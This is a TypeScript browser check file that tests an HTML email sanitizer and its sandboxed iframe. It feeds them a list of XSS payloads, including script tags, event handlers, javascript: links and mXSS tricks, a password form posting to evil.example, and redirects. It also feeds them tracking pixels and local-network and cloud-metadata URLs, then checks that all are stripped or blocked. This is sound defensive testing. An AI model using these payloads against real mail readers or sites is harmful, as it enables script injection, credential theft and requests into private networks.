/**
 * Attack checks for the HTML mail reader. They need a real browser (DOMParser, frames, CSP), so run them on the dev
 * server: open the app, then in the console `await (await import("/src/lib/sanitize-email.check.ts")).runChecks()`.
 */
import { frameDocument, sanitizeEmail } from "./sanitize-email";

type Result = { name: string; ok: boolean; detail?: string };

const ATTACKS = [
  "<script>parent.__pwned='script'</script>",
  "<img src=x onerror=\"parent.__pwned='onerror'\">",
  "<svg onload=\"parent.__pwned='svg'\"><script>parent.__pwned='svg-script'</script></svg>",
  "<a href=\"javascript:parent.__pwned='js-link'\">click</a>",
  "<iframe srcdoc=\"<script>parent.parent.__pwned='nested'</script>\"></iframe>",
  "<object data=\"data:text/html,<script>parent.__pwned='object'</script>\"></object>",
  "<form action=\"https://evil.example/steal\"><input name=password><button>Log in</button></form>",
  "<meta http-equiv=\"refresh\" content=\"0;url=https://evil.example\">",
  "<base href=\"https://evil.example/\"><a href=\"/x\">relative</a>",
  "<div style=\"background:url(https://tracker.example/bg.gif)\">bg</div>",
  "<style>@import url(https://tracker.example/x.css); body{background:url(https://tracker.example/b.gif)}</style>",
  "<img src=\"https://tracker.example/pixel.gif\" width=1 height=1>",
  "<link rel=stylesheet href=\"https://tracker.example/l.css\">",
  "<div style=\"width:expression(alert(1))\">ie</div>",
  "<math><mtext><table><mglyph><style><img src=x onerror=\"parent.__pwned='mxss'\">",
  "<noscript><p title=\"</noscript><img src=x onerror=parent.__pwned='noscript'>\">",
].join("\n");

export async function runChecks(): Promise<{ passed: number; failed: number; results: Result[] }> {
  const results: Result[] = [];
  const check = (name: string, ok: boolean, detail?: string) => results.push({ name, ok, detail });

  // 1. What the sanitizer emits.
  const clean = sanitizeEmail("<p>Hello</p>" + ATTACKS, { showImages: false, hideQuote: true }).html;
  check("no script tags", !/<script/i.test(clean));
  check("no event handler attributes", !/\son\w+\s*=/i.test(clean), clean.match(/\son\w+\s*=[^>]*/i)?.[0]);
  check("no javascript: URLs", !/javascript:/i.test(clean));
  check("no frames, objects, forms, inputs, svg, math, meta, base, link", !/<(iframe|object|embed|form|input|button|svg|math|meta|base|link)\b/i.test(clean));
  check("no remote image src while images are hidden", !/src="https?:/i.test(clean));
  check("no IE expression()", !/expression\s*\(/i.test(clean));
  check("kept the real content", clean.includes("<p>Hello</p>"));

  const counted = sanitizeEmail("<img src='https://a.example/1.png'><img src='http://b.example/2.png'><img src='data:image/png;base64,AAAA'>", { showImages: false, hideQuote: true });
  check("counts remote images, not inline ones", counted.remoteImages === 2, String(counted.remoteImages));
  // Open trackers: hidden, or one pixel in every size given. Never loaded, never counted, even with images shown.
  const pixels = "<img src='https://t.example/a' width=1 height=1><img src='https://t.example/b' style='display: none; width: 1px; height: 1px;'><img src='https://t.example/c' height='0'><img src='https://t.example/d' style='visibility:hidden'><img src='https://t.example/e' style='width:1px;height:1px'>";
  const tracked = sanitizeEmail(pixels + "<img src='https://a.example/logo.png' width=120 height=40><img src='https://a.example/rule.png' width=600 height=1>", { showImages: true, hideQuote: true });
  check("tracking pixels are never loaded or counted, and real images beside them still are", tracked.remoteImages === 2 && !/t\.example/.test(tracked.html.replace(/alt="[^"]*"/g, "")) && tracked.html.includes("logo.png") && tracked.html.includes("rule.png"), tracked.remoteImages + " " + tracked.html.slice(0, 200));
  check("a message with only tracking pixels has no images to show", sanitizeEmail("<p>Hi</p>" + pixels, { showImages: false, hideQuote: true }).remoteImages === 0);
  const shown = sanitizeEmail("<img src='https://a.example/1.png'>", { showImages: true, hideQuote: true });
  check("shows remote images when asked", shown.html.includes("src=\"https://a.example/1.png\""));
  check("the frame turns off DNS prefetch, so link hosts aren't looked up as the message opens", frameDocument("<a href='https://tracker.example/x'>x</a>", false, "light").includes("x-dns-prefetch-control\" content=\"off\""));
  check("links open in a new tab without opener", sanitizeEmail("<a href='https://example.com'>x</a>", { showImages: false, hideQuote: true }).html.includes("rel=\"noopener noreferrer\""));

  // A form answers form.tagName, form.remove, form.children… with its own fields of that name. One such
  // message must not throw inside the reader, which blanks the whole app.
  const clobber = (name: string, outside = false) => { try { return sanitizeEmail(outside ? "<p>Hello</p><form id=f></form><input form=f name=" + name + ">" : "<p>Hello</p><form><input name=" + name + "></form>", { showImages: false, hideQuote: true }).html; } catch (e) { return "threw: " + (e instanceof Error ? e.message : String(e)); } };
  const names = ["tagName", "remove", "children", "attributes", "childNodes", "replaceWith", "nodeType", "textContent", "matches", "querySelector", "getAttribute", "removeAttribute", "parentNode", "nextSibling", "lastChild", "innerHTML", "outerHTML"];
  const broken = names.flatMap(n => [clobber(n), clobber(n, true)]).filter(h => h !== "<p>Hello</p>");
  check("a form whose fields are named after DOM properties is dropped like any form (" + names.length * 2 + " cases)", broken.length === 0, broken[0]);
  const named = ["body", "head", "querySelectorAll", "documentElement", "createElement"].map(n => { try { return sanitizeEmail("<p>Hello</p><img name=" + n + " src='data:image/png;base64,AAAA'><form name=" + n + "></form><embed name=" + n + ">", { showImages: false, hideQuote: true }).html; } catch (e) { return "threw: " + String(e); } });
  check("elements named after document properties change nothing, and no name is kept", named.every(h => h.startsWith("<p>Hello</p><img") && !/name=/.test(h)), named.find(h => !h.startsWith("<p>Hello</p><img") || /name=/.test(h)));
  const unreadable = (() => { const real = DOMParser.prototype.parseFromString; DOMParser.prototype.parseFromString = () => { throw new Error("boom"); }; try { return sanitizeEmail("<p>Hello <b>there</b></p><script>x</script>", { showImages: false, hideQuote: true }); } finally { DOMParser.prototype.parseFromString = real; } })();
  check("markup the sanitizer can't read is shown as escaped text, never thrown", unreadable.html === "<div style=\"white-space:pre-wrap\">Hello there</div>" && unreadable.remoteImages === 0, unreadable.html);

  // Show images must not turn a message into requests to this app or to devices on the local network.
  const near = ["http://localhost:5190/api/ui/stream", "http://127.0.0.1:5290/x", "http://2130706433/x", "http://0x7f.1/x", "http://[::1]/x", "http://[::ffff:127.0.0.1]/x", "http://192.168.1.1/reboot", "http://10.0.0.1/x", "http://172.16.0.1/x", "http://169.254.169.254/x", "http://router/x", "http://printer.local/x", "http://0.0.0.0/x", "http://100.100.1.1/x", location.origin + "/api/ui/stream", "http://[fd00::1]/x", "http://[fe80::1]/x"];
  const nearShown = sanitizeEmail(near.map(u => "<img src='" + u + "'>").join(""), { showImages: true, hideQuote: true });
  check("with images shown, none of " + near.length + " addresses on this Mac or the local network is loaded or counted", !/src=/.test(nearShown.html) && nearShown.remoteImages === 0, /src="[^"]*"/.exec(nearShown.html)?.[0] ?? String(nearShown.remoteImages));
  const far = sanitizeEmail("<img src='https://cdn.example.com/a.png'><img src='http://172.32.0.1/a.png'><img src='https://10.example.com/a.png'><img src='http://100.128.0.1/a.png'><img src='https://192.168.example.org/a.png'>", { showImages: true, hideQuote: true });
  check("...and public addresses still are", far.remoteImages === 5 && (far.html.match(/src="http/g) ?? []).length === 5, far.html);
  const headStyle = sanitizeEmail("<html><head><style onload=\"parent.__pwned='style'\" media=\"screen\" id=x>p{color:red}</style></head><body><p>Hi</p></body></html>", { showImages: false, hideQuote: true }).html;
  check("a style block from the head keeps its media and nothing else", headStyle === "<style media=\"screen\">p{color:red}</style><p>Hi</p>", headStyle);

  const gmailReply = "<div dir=ltr>New text</div><br><div class=gmail_quote><div class=gmail_attr>On Thu wrote:</div><blockquote>old</blockquote></div>";
  const hidden = sanitizeEmail(gmailReply, { showImages: false, hideQuote: true });
  check("hides Gmail quoted history", hidden.quoted && !hidden.html.includes("old") && hidden.html.includes("New text"));
  check("shows it when asked", sanitizeEmail(gmailReply, { showImages: false, hideQuote: false }).html.includes("old"));

  check("trailing line breaks are trimmed", sanitizeEmail("<div dir=ltr>Hi<br><br></div><br>", { showImages: false, hideQuote: true }).html === "<div dir=\"ltr\">Hi</div>", sanitizeEmail("<div dir=ltr>Hi<br><br></div><br>", { showImages: false, hideQuote: true }).html);

  check("plain mail follows the app theme", !sanitizeEmail("<div dir=ltr>hey <b>you</b></div>", { showImages: false, hideQuote: true }).styled);
  check("mail with its own backgrounds keeps its paper", sanitizeEmail("<table bgcolor=\"#f4f4f4\"><tr><td style=\"background-color:#fff\">News</td></tr></table>", { showImages: false, hideQuote: true }).styled);

  // 2. What a real sandboxed frame does with the raw attacks, even if the sanitizer missed something.
  (window as unknown as { __pwned?: string }).__pwned = undefined;
  const requests: string[] = [];
  const observer = new PerformanceObserver(list => list.getEntries().forEach(e => { if (/evil|tracker/.test(e.name)) requests.push(e.name); }));
  observer.observe({ type: "resource", buffered: false });
  const frame = document.createElement("iframe");
  frame.setAttribute("sandbox", "allow-same-origin allow-popups allow-popups-to-escape-sandbox");
  frame.style.cssText = "position:fixed;left:-9999px;width:600px;height:400px";
  // Deliberately unsanitized: this tests the frame and its policy on their own.
  frame.srcdoc = frameDocument("<p>raw</p>" + ATTACKS, false, "light");
  document.body.append(frame);
  await new Promise(r => setTimeout(r, 1500));
  check("frame ran no script even with raw attacks", (window as unknown as { __pwned?: string }).__pwned === undefined, (window as unknown as { __pwned?: string }).__pwned);
  check("frame made no requests to tracker or evil hosts", requests.length === 0, requests.join(", "));
  check("frame stayed on its own document", frame.contentDocument?.body?.textContent?.includes("raw") ?? false);
  observer.disconnect();
  frame.remove();

  // A cell that only held a blocked image collapses, so text beside it isn't pushed off-centre (Google's attachment pill).
  const pill = sanitizeEmail('<table><tr><td style="padding:3px 10px;width:14px" width="14"><img width="14" src="https://x.example/i.png"></td><td>attachment-1</td></tr></table>', { showImages: false, hideQuote: false }).html;
  check("a cell holding only a blocked image shrinks to its leading padding", (() => { const td = /<td[^>]*>/.exec(pill)?.[0] ?? ""; return /width: 0(px)?;/.test(td) && /padding: 3px 0(px)? 3px 10px;|padding-right: 0(px)?;[^"]*padding-left: 10px/.test(td); })(), pill.slice(0, 160));
  const kept = sanitizeEmail('<table><tr><td style="padding:4px"><img src="data:image/png;base64,iVBORw0KGgo="></td><td style="padding:4px"><img src="https://x.example/i.png"> Logo</td></tr></table>', { showImages: false, hideQuote: false }).html;
  check("cells with an inline image or text keep their size", !/width: 0(px)?;/.test(kept), kept.slice(0, 160));

  const failed = results.filter(r => !r.ok).length;
  return { passed: results.length - failed, failed, results };
}
